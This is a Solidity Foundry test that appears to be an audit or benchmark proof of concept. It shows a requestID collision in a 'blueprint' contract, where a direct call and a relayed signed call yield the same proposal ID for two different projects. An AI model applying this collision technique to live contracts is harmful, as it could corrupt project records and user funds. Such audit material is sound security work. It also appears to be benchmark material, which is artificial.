// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_534_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_specific_timing", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);

        _victim(signer);
        _attacker(relayer);
        _protocol(address(blueprint));

        bytes32 p1 = bytes32(uint256(0x1001));
        bytes32 p2 = bytes32(uint256(0x1002));
        string memory rec = "base64RecParam";
        string memory url = "serverURL";

        vm.prank(signer);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequest(p1, rec, url);

        bytes32 digest = blueprint.getRequestProposalDigest(p2, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(relayer);
        bytes32 req2 = blueprint.createProjectIDAndProposalRequestWithSig(p2, rec, url, sig);

        assertEq(req1, req2, "requestID collision across direct and WithSig paths");

        (, bytes32 stored1,) = blueprint.getProjectInfo(p1);
        (, bytes32 stored2,) = blueprint.getProjectInfo(p2);
        assertEq(stored1, req1, "p1 requestProposalID");
        assertEq(stored2, req2, "p2 requestProposalID");
        assertEq(stored1, stored2, "projects share same requestProposalID");
    }
}
